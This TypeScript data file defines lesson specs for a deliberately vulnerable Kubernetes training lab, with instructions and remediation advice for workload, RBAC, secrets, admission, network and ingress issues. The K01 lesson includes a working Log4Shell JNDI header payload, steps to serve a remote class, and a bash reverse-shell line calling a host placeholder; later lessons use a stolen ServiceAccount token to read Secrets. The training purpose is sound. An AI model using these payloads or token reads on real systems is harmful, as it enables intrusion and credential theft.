export interface KubernetesLessonSpec {
  code: string;
  name: string;
  description: string;
  introduction: string;
  conceptImageAlt: string;
  deploymentImageAlt: string;
  cardImageAlt: string;
  hint: string;
  liveAssessment?: {
    evidence: string;
    instructions?: string;
    submission: string;
  };
  conclusion: string;
}

export const kubernetesLessons: KubernetesLessonSpec[] = [
  {
    code: 'K01',
    name: 'K01: Insecure Workload Configurations',
    description:
      'Use the unsafe Log4Shell workload to assess the impact of a privileged container.',
    introduction:
      'The MAD Goat unsafe Log4Shell service records the X-API-Version request header with Log4j 2.8.2. A successful lookup gives an attacker code execution in that service process. Its pod runs as root with privileged mode enabled, so K01 follows the full chain from application compromise to the container execution boundary.',
    conceptImageAlt:
      'A Log4Shell request reaches a vulnerable application process, which then runs with the permissions supplied by the pod security context.',
    deploymentImageAlt:
      'The public mad4shell-unsafe service logs the X-API-Version header. Its container runs as root with privileged mode enabled.',
    cardImageAlt: 'Workload security shield',
    hint: 'Compare the escalation setting and writable paths. The application still needs to write to its cache.',
    liveAssessment: {
      evidence:
        'Use the cluster callback listener at lesson.default.svc.cluster.local:1389 with the unsafe service, then use Explore to compare the compromised workload’s security context with the restricted candidate.',
      instructions: `<ol>
        <li><p>Send the lookup. The unsafe service logs the <code>X-API-Version</code> header with a vulnerable Log4j, so it connects to the callback listener at <code>lesson.default.svc.cluster.local:1389</code>.</p>
          <pre><code>curl -sS \\
  -H 'X-API-Version: \${jndi:ldap://lesson.default.svc.cluster.local:1389/k01}' \\
  http://madgoat.tech/api/goat4shell-unsafe/goatShell</code></pre>
          <p>The request can take about 20 seconds. Use Explore and check <code>observations.log4shellListener.callbackObserved</code>. A value of <code>true</code> shows that the unsafe pod reached the listener. The listener only records the connection. It does not return a payload, and this trigger does not give you a shell.</p></li>
        <li><p><strong>Optional, lab only: serve a JNDI reference.</strong> To make the lookup load a class, run a reference server yourself. The lab does not start one. The files are in <code>scripts/jndi-lab/</code> in the deployment repository.</p>
          <ol>
            <li><p>Compile the benign payload. It runs <code>id</code> and writes the output to <code>/tmp/k01-jndi-proof.txt</code> in the container. Do not commit the <code>.class</code> files.</p>
              <pre><code>cd scripts/jndi-lab
docker run --rm -v "$PWD":/w -w /w eclipse-temurin:17-jdk javac Exec.java</code></pre></li>
            <li><p>Serve the class over HTTP from the same folder. Bind to an address that the Minikube pods can reach.</p>
              <pre><code>python3 -m http.server 8000 --bind &lt;host-ip-reachable-from-minikube&gt;</code></pre></li>
            <li><p>Start the LDAP reference server and point its codebase at the HTTP server.</p>
              <pre><code>python3 ldap_reference_server.py --listen 0.0.0.0:1390 \\
  --codebase http://&lt;host-ip-reachable-from-minikube&gt;:8000/ --factory Exec</code></pre></li>
            <li><p>Allow remote class loading in the unsafe pod. JDK 17 blocks remote codebases by default, so set this environment variable on the <code>mad4shell-unsafe</code> workload and redeploy it.</p>
              <pre><code>JAVA_TOOL_OPTIONS=-Dcom.sun.jndi.ldap.object.trustURLCodebase=true</code></pre></li>
            <li><p>Send the lookup to the reference server instead of the lesson listener.</p>
              <pre><code>curl -sS \\
  -H 'X-API-Version: \${jndi:ldap://&lt;host-ip-reachable-from-minikube&gt;:1390/k01}' \\
  http://madgoat.tech/api/goat4shell-unsafe/goatShell</code></pre></li>
            <li><p><strong>Optional: get an interactive shell.</strong> The payload runs its command with <code>sh</code>, which is <code>dash</code> in this image and has no <code>/dev/tcp</code>. Change the command to <code>bash</code>, which the image includes, and point it at a listener on your own machine.</p>
              <ol>
                <li><p>On your machine, start a listener on a port the Minikube pods can reach, for example <code>4444</code>.</p>
                  <pre><code>nc -lvnp 4444          # Linux (GNU netcat)
nc -l 4444             # macOS (BSD netcat)</code></pre></li>
                <li><p>In <code>scripts/jndi-lab/Exec.java</code>, replace the <code>sh</code> command string with this line, using your machine's IP address reachable from Minikube. Recompile and restart the HTTP server as in step 1.</p>
                  <pre><code>new ProcessBuilder("bash", "-c", "bash -i &gt;&amp; /dev/tcp/&lt;your-ip&gt;/4444 0&gt;&amp;1").start();</code></pre></li>
                <li><p>Send the lookup from step 5 again. The listener shows a prompt. Run the privilege checks there, for example <code>id</code> and <code>grep Cap /proc/self/status</code>.</p></li>
              </ol>
              <p>Use this only in the disposable lab. Close the listener when you finish.</p></li>
            <li><p>Read the marker from the pod. This does not open a shell.</p>
              <pre><code>kubectl exec deployment/mad4shell-unsafe -- cat /tmp/k01-jndi-proof.txt</code></pre></li>
            <li><p>Clean up. Stop both servers, remove the environment variable, and run <code>kubectl exec deployment/mad4shell-unsafe -- rm -f /tmp/k01-jndi-proof.txt</code>.</p></li>
          </ol>
          <p>Keep ports 8000 and 1390 closed to anything outside the lab network.</p></li>
        <li><p>Run the privilege checks in the unsafe pod. The trigger does not give you a shell, so use <code>kubectl exec</code> from your lab terminal.</p>
          <pre><code>kubectl exec deployment/mad4shell-unsafe -- id
kubectl exec deployment/mad4shell-unsafe -- grep -E 'Cap(Prm|Eff)' /proc/1/status</code></pre>
          <p>The unsafe pod runs as UID <code>0</code>. Its effective capabilities reflect the privileged container boundary.</p></li>
        <li><p>Use Explore or the Deployment manifest to confirm <code>securityContext.privileged: true</code>.</p></li>
      </ol>`,
      submission: 'Submit the flag recovered from the compromised workload.',
    },
    conclusion:
      'Run the workload with only the privileges it needs. Keep the container root filesystem read-only and mount a writable volume for the cache. Verify a normal cache write and confirm that a write to the root filesystem is denied.',
  },
  {
    code: 'K02',
    name: 'K02: Overly Permissive Authorization',
    description:
      'Use the compromised workload token to inspect excessive Kubernetes API access.',
    introduction:
      'After establishing the K01 Log4Shell foothold, inspect the unsafe pod’s mounted ServiceAccount token. A ServiceAccount gives a workload an identity and role-based access control determines which Kubernetes API operations that identity can perform. The lab deliberately grants the default identity excessive read access.',
    conceptImageAlt:
      'The ServiceAccount identifies the caller, the role defines allowed operations, and the binding connects them.',
    deploymentImageAlt:
      'The lesson Deployment uses the default ServiceAccount. The mad-secrets-reader-binding connects that account to the mad-secrets-reader Role.',
    cardImageAlt: 'ServiceAccount and permission key',
    hint: 'For each expected access decision, name the identity, operation, resource, and namespace.',
    liveAssessment: {
      evidence:
        'From the K01 foothold, use the mounted token for a read-only Kubernetes API request. Then use Explore to compare the result with the intended workload permission.',
      instructions: `<ol>
        <li><p>From the unsafe pod shell, create references to its mounted token and CA certificate.</p>
          <pre><code>TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
CA=/var/run/secrets/kubernetes.io/serviceaccount/ca.crt</code></pre></li>
        <li><p>Use that token for a read-only request to the K02 training Secret.</p>
          <pre><code>curl -sS --cacert "$CA" \\
  -H "Authorization: Bearer $TOKEN" \\
  https://kubernetes.default.svc/api/v1/namespaces/default/secrets/mad-k02-proof</code></pre>
          <p>Record the identity, verb, resource, and namespace. Do not modify the Secret.</p></li>
        <li><p>Use Explore to obtain the training marker only after confirming the read.</p></li>
      </ol>`,
      submission: 'Submit the flag recovered from the training Secret.',
    },
    conclusion:
      'Give each workload a dedicated ServiceAccount. Scope the reporting workload’s permission to its required read and disable token automount for the background workload. Confirm that the required read works and that unrelated reads are denied after an upgrade.',
  },
  {
    code: 'K03',
    name: 'K03: Secrets Management Failures',
    description:
      'Inspect configuration exposed from a compromised workload and plan a safe credential rotation.',
    introduction:
      'After establishing the K01 Log4Shell foothold, use the same mounted ServiceAccount token to inspect the lesson configuration. ConfigMaps hold ordinary settings, yet the lab deliberately places a database credential key next to a connection timeout. Two replicas use that credential, so remediation needs a coordinated replacement.',
    conceptImageAlt:
      'A ConfigMap stores the connection timeout and a Secret stores the database credential. The application has two replicas.',
    deploymentImageAlt:
      'The lesson Deployment imports env-lesson and connects to db-lesson. The ConfigMap includes a database password key and its value is redacted.',
    cardImageAlt: 'Credential lock',
    hint: 'Look for separate evidence that the new credential works and the old one has been revoked.',
    liveAssessment: {
      evidence:
        'From the K01 foothold, read the ConfigMap through the Kubernetes API and record only the exposed key names. Use Explore for the training marker.',
      instructions: `<ol>
        <li><p>Reuse the mounted ServiceAccount token and CA certificate from K02.</p></li>
        <li><p>Read the ConfigMap through the Kubernetes API.</p>
          <pre><code>curl -sS --cacert "$CA" \\
  -H "Authorization: Bearer $TOKEN" \\
  https://kubernetes.default.svc/api/v1/namespaces/default/configmaps/env-lesson</code></pre>
          <p>Identify <code>DB_PASSWORD</code> and ordinary settings such as connection configuration. Keep credential values out of notes and screenshots.</p></li>
        <li><p>Use Explore to confirm that the credential key is exposed and recover the training marker.</p></li>
      </ol>`,
      submission: 'Submit the flag recovered from the exposed ConfigMap.',
    },
    conclusion:
      'Store ordinary settings in ConfigMaps and restrict access to Secrets. When credential overlap is supported, verify every consumer on the replacement before revoking the old value. Check that the old value is rejected and review where historical copies could remain.',
  },
  {
    code: 'K04',
    name: 'K04: Lack of Policy Enforcement',
    description:
      'Decide which releases an approved-registry policy should admit.',
    introduction:
      'A release from a vendor registry went through despite a policy finding. An admission decision determines whether Kubernetes accepts a request. A report-only policy can record a violation while allowing the request. The team is moving to enforcement and has granted one temporary exception.',
    conceptImageAlt:
      'Report-only mode records violations, exceptions have a scope and expiry, and enforcement can deny a request.',
    deploymentImageAlt:
      'Minikube runs Kyverno with mad-goat-allow-all in Audit mode. K04 uses a recorded registry case to compare a finding, an admission decision, and an exception expiry.',
    cardImageAlt: 'Admission policy checklist',
    hint: 'Read the admission decision for the first rollout. Compare the exception expiry with the time of the second rollout.',
    liveAssessment: {
      evidence:
        'Use a server-side dry run to see whether the current admission configuration accepts an insecure Pod specification. No Pod is created.',
      instructions: `<ol>
        <li><p>From the lab terminal, submit this disposable specification with server-side dry run.</p>
          <pre><code>kubectl apply --dry-run=server -f - &lt;&lt;'EOF'
apiVersion: v1
kind: Pod
metadata:
  name: k04-admission-check
spec:
  restartPolicy: Never
  containers:
    - name: check
      image: busybox:1.36
      command: ["sh", "-c", "exit 0"]
      securityContext:
        privileged: true
EOF</code></pre></li>
        <li><p>Compare the accepted dry run with the recorded registry finding and admission decision in the case evidence.</p></li>
        <li><p>Confirm the Pod does not exist after the check.</p>
          <pre><code>kubectl get pod k04-admission-check --ignore-not-found</code></pre></li>
      </ol>`,
      submission:
        'After the dry run, recover and submit the admission canary flag.',
    },
    conclusion:
      'Check admission outcomes when rolling out an enforcement policy. A compliant release should still pass, and a violating release should be denied once its exception expires.',
  },
  {
    code: 'K05',
    name: 'K05: Missing Network Segmentation',
    description:
      'Use the compromised workload to compare required service traffic with lateral reachability.',
    introduction:
      'After establishing the K01 Log4Shell foothold, test the network paths available to that same workload. The application needs its database and DNS. It has no dependency on the identity service. A NetworkPolicy selects pods by label and controls incoming or outgoing connections.',
    conceptImageAlt:
      'Check source egress, the connection protocol and port, and destination ingress.',
    deploymentImageAlt:
      'The lesson Deployment needs db-lesson. Compare its observed identity service reachability with the destinations selected by mad-network.',
    cardImageAlt: 'Network policy and connected workloads',
    hint: 'Check the policy selectors at both ends of a connection and include DNS in your expected flows.',
    liveAssessment: {
      evidence:
        'From the K01 foothold, test DNS and the identity-service route, then recover the flag from the reachable Service metadata.',
      instructions: `<ol>
        <li><p>From the unsafe pod shell, confirm name resolution for the required database and unrelated identity service.</p>
          <pre><code>getent hosts db-lesson
getent hosts mad-keycloak</code></pre></li>
        <li><p>Make a read-only request to the identity service. A response shows that the compromised workload can reach an unrelated destination.</p>
          <pre><code>curl -sS -o /dev/null -w '%{http_code}\\n' \\
  http://mad-keycloak:8080/realms/MADGoat/.well-known/openid-configuration</code></pre></li>
        <li><p>Read the reachable Service metadata with the mounted token and recover annotation <code>io.mad.flag/k05</code>. Record the source, destination, port, direction, and expected policy decision.</p></li>
      </ol>`,
      submission:
        'Submit the flag recovered from the reachable service metadata.',
    },
    conclusion:
      'Allow the traffic the application requires and verify both permitted and denied connections. Rerun those checks after changing workload labels, since labels determine which pods a policy selects.',
  },
  {
    code: 'K06',
    name: 'K06: Overly Exposed Components',
    description:
      'Keep the application public and restrict the dashboard to operators.',
    introduction:
      'A public application and an operator dashboard have different audiences. After a K01 application compromise, a publicly exposed management route gives the attacker an additional route to inspect. An ingress route connects a listener to a backend, and TLS protects traffic in transit. A separate access control checks whether a requester is authorized to use the dashboard.',
    conceptImageAlt:
      'A listener accepts traffic, a route matches requests and applies controls, and a backend serves the application or dashboard.',
    deploymentImageAlt:
      'The Traefik web listener serves separate webapp and dashboard routes. Review the dashboard route for operator access controls.',
    cardImageAlt: 'Ingress routes and management boundary',
    hint: 'Check where the route selects its backend and where it verifies the requester’s operator access.',
    liveAssessment: {
      evidence:
        'From the unsafe pod or lab terminal, request the dashboard through the Traefik service, then recover the flag from the exposed route metadata.',
      instructions: `<ol>
        <li><p>Request the dashboard using the cluster’s public host rule.</p>
          <pre><code>curl -i -H 'Host: madgoat.tech' \\
  http://madgoat-traefik/dashboard/</code></pre></li>
        <li><p>From the lab terminal, inspect the route configuration that exposes that backend.</p>
          <pre><code>kubectl get ingressroute dashboard -o yaml</code></pre></li>
        <li><p>Read the route metadata with the mounted token and recover annotation <code>io.mad.flag/k06</code>. Compare the dashboard route with the separate web application route.</p></li>
      </ol>`,
      submission: 'Submit the flag recovered from the exposed dashboard route.',
    },
    conclusion:
      'Keep the dashboard on a route with operator access enforced. Verify that the public application works, an authorized operator can reach the dashboard, and a public request to the dashboard is denied.',
  },
  {
    code: 'K09',
    name: 'K09: Broken Authentication Mechanisms',
    description:
      'Use the compromised workload token to show why shared identities prevent attribution.',
    introduction:
      'After establishing the K01 Log4Shell foothold, inspect the token mounted in that compromised pod. Two unrelated workloads share the namespace’s default ServiceAccount, so both present the same identity to the Kubernetes API. A pod template can name a dedicated ServiceAccount. An existing template that omits the field uses the namespace default.',
    conceptImageAlt:
      'The pod template selects a ServiceAccount, which identifies the workload in API audit records.',
    deploymentImageAlt:
      'The lesson and profile Deployments both use the default ServiceAccount, so their API caller identity is shared.',
    cardImageAlt: 'Distinct workload identities',
    hint: 'Check whether the template exists before drawing a conclusion from a missing ServiceAccount field.',
    liveAssessment: {
      evidence:
        'From the K01 foothold, identify the mounted default ServiceAccount, then use Explore to compare the lesson and profile workloads.',
      instructions: `<ol>
        <li><p>Inspect the ServiceAccount identity mounted in the compromised pod.</p>
          <pre><code>cat /var/run/secrets/kubernetes.io/serviceaccount/namespace
ls /var/run/secrets/kubernetes.io/serviceaccount</code></pre></li>
        <li><p>From the lab terminal, compare the two workload templates.</p>
          <pre><code>kubectl get deployment lesson -o yaml
kubectl get deployment profile -o yaml</code></pre></li>
        <li><p>Use Explore to record the effective identities. Treat a missing template as unknown and an existing template without <code>serviceAccountName</code> as the namespace default.</p></li>
      </ol>`,
      submission:
        'Submit the flag recovered from the shared workload identity metadata.',
    },
    conclusion:
      'Assign distinct ServiceAccounts and mount tokens only where needed. Verify which identity each running workload uses and confirm that permitted API activity appears under the expected identity in audit records.',
  },
];
